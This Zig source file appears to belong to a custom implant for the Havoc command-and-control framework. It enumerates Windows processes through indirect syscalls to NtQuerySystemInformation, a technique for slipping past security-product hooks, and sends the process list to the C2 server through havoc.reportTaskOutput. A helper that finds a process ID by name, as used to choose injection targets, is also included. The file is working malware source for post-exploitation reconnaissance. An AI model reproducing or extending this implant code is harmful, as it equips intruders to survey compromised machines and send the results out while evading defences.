const std = @import("std");
const syscalls = @import("syscalls.zig");
const defs = @import("../definitions/definitions.zig");
const common = @import("../common.zig");
const havoc = @import("../network/havoc.zig");
const dbg = common.dbg;

pub fn listProcesses(allocator: std.mem.Allocator) !void {
    dbg("Gathering Process List via Indirect Syscall (NtQuerySystemInformation)...", .{});

    var buffer_size: u32 = 0x10000; // 64KB initial buffer
    var buffer = try allocator.alloc(u8, buffer_size);
    defer allocator.free(buffer);

    var return_length: u32 = 0;

    // 1. Query System Info (Loop until buffer is big enough)
    while (true) {
        const status = syscalls.NtQuerySystemInformation(
            defs.SystemProcessInformation,
            buffer.ptr,
            buffer_size,
            &return_length,
        );

        if (status == 0) break; // STATUS_SUCCESS

        if (status == 0xC0000004) { // STATUS_INFO_LENGTH_MISMATCH
            allocator.free(buffer);
            buffer_size = return_length + 0x2000; // Add some padding
            buffer = try allocator.alloc(u8, buffer_size);
            continue;
        }

        dbg("NtQuerySystemInformation failed with status: 0x{X}", .{status});
        return error.SyscallFailed;
    }

    var output_list = std.ArrayList(u8).empty;
    defer output_list.deinit(allocator);

    try output_list.appendSlice(allocator, "PID    | Name\n");
    try output_list.appendSlice(allocator, "-------|------------------------------\n");

    // 2. Parse the buffer
    var offset: usize = 0;
    while (true) {
        const p_info: *defs.SYSTEM_PROCESS_INFORMATION = @ptrCast(@alignCast(buffer[offset..].ptr));
        const pid = @as(u32, @intCast(@intFromPtr(p_info.UniqueProcessId)));

        var name_buf: [256]u8 = undefined;
        var name_len: usize = 0;

        if (p_info.ImageName.Buffer) |name_ptr| {
            const u16_len = p_info.ImageName.Length / 2;
            const u16_name = name_ptr[0..u16_len];
            
            // Convert UTF-16 to UTF-8
            var i: usize = 0;
            while (i < u16_len and i < name_buf.len) : (i += 1) {
                const c = u16_name[i];
                name_buf[i] = if (c < 128) @as(u8, @truncate(c)) else '?';
            }
            name_len = i;
        } else {
            const idle = "[System Idle Process]";
            std.mem.copyForwards(u8, &name_buf, idle);
            name_len = idle.len;
        }

        const line = try std.fmt.allocPrint(allocator, "{d: <6} | {s}\n", .{ pid, name_buf[0..name_len] });
        defer allocator.free(line);
        try output_list.appendSlice(allocator, line);

        if (p_info.NextEntryOffset == 0) break;
        offset += p_info.NextEntryOffset;
    }

    try havoc.reportTaskOutput(allocator, 0x10, output_list.items);
    dbg("Process listing complete and reported to C2.", .{});
}

pub fn findProcessIdByName(allocator: std.mem.Allocator, target_name: []const u8) !?u32 {
    var buffer_size: u32 = 0x10000;
    var buffer = try allocator.alloc(u8, buffer_size);
    defer allocator.free(buffer);

    var return_length: u32 = 0;

    while (true) {
        const status = syscalls.NtQuerySystemInformation(
            defs.SystemProcessInformation,
            buffer.ptr,
            buffer_size,
            &return_length,
        );
        if (status != 0) {
            if (status == 0xC0000004) {
                allocator.free(buffer);
                buffer_size = return_length + 0x2000;
                buffer = try allocator.alloc(u8, buffer_size);
                continue;
            }
            dbg("NtQuerySystemInformation failed in findProcessIdByName with status: 0x{X}", .{status});
            return error.SyscallFailed;
        }
        break;
    }

    var offset: usize = 0;
    while (true) {
        const p_info: *defs.SYSTEM_PROCESS_INFORMATION = @ptrCast(@alignCast(buffer[offset..].ptr));
        const pid = @as(u32, @intCast(@intFromPtr(p_info.UniqueProcessId)));

        if (p_info.ImageName.Buffer) |name_ptr| {
            const name_len = p_info.ImageName.Length / 2;
            const name_u16 = name_ptr[0..name_len];
            if (compareUtf16WithUtf8(name_u16, target_name)) {
                return pid;
            }
        }

        if (p_info.NextEntryOffset == 0) break;
        offset += p_info.NextEntryOffset;
    }
    return null;
}

fn compareUtf16WithUtf8(utf16: []const u16, utf8: []const u8) bool {
    var utf8_idx: usize = 0;
    for (utf16) |c16| {
        if (utf8_idx >= utf8.len) return false;
        // Simple comparison for ASCII-compatible characters in UTF16
        if (c16 > 127) return false; // Non-ASCII not supported in this simple compare
        if (@as(u8, @intCast(c16)) != utf8[utf8_idx]) return false;
        utf8_idx += 1;
    }
    return utf8_idx == utf8.len;
}
